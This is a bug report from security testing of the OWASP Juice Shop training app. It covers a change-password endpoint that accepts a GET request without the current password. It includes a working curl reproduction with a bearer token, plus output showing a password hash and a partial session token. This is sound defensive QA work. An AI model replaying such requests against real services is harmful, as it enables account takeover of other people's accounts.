# JS-008 Password change succeeds without the current password

| Field       | Value                                                                                                                                        |
| ----------- | -------------------------------------------------------------------------------------------------------------------------------------------- |
| Severity    | S1 Critical                                                                                                                                  |
| Priority    | P1                                                                                                                                           |
| Status      | Known (by design)                                                                                                                            |
| Story       | US-04, US-30                                                                                                                                 |
| OWASP       | A07:2025 Authentication Failures · API2:2023 Broken Authentication                                                                           |
| Environment | Juice Shop 20.2.0, `bkimminich/juice-shop:v20.2.0@sha256:8739101ade29358abb5469ee66ae78e582c97ed0a5543a4ad102e5fa5193526b`                   |
| Tracked by  | `targets/juice-shop/tests/api/auth.spec.ts` ("a password change without the current password is refused", `DEFECTS.passwordChangeNoCurrent`) |

## Preconditions

One signed-in customer (A).

## Steps to reproduce

```bash
source docs/bugs/repro-env.sh
NEW='Sg-new-Pass9x'
# No current= parameter at all.
curl -s -w '\nHTTP %{http_code}\n' "$BASE/rest/user/change-password?new=$NEW&repeat=$NEW" \
  -H "Authorization: Bearer $TOKEN_A" | cut -c1-120
# The new password now works.
login "$EMAIL_A" "$NEW" | cut -c1-60
```

## Expected

HTTP 400 or 401: changing a password needs the current one. A wrong current password is correctly refused with 401
(see the passing tests in the same spec), so only the missing parameter is affected.

## Actual

HTTP 200. The password is changed and the new one signs in.

## Evidence

```text
{"user":{"id":58,"username":"","email":"sg+forkc-3-a@shopguard.test","password":"168605e4368cc7426ce71cb60aef1abf",...
HTTP 200
{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7Iml
```

## Impact

Anyone holding a session token for a few seconds (stolen token, unattended browser, cross-site request: the endpoint
is a GET) can take the account over permanently by setting a password the owner does not know.
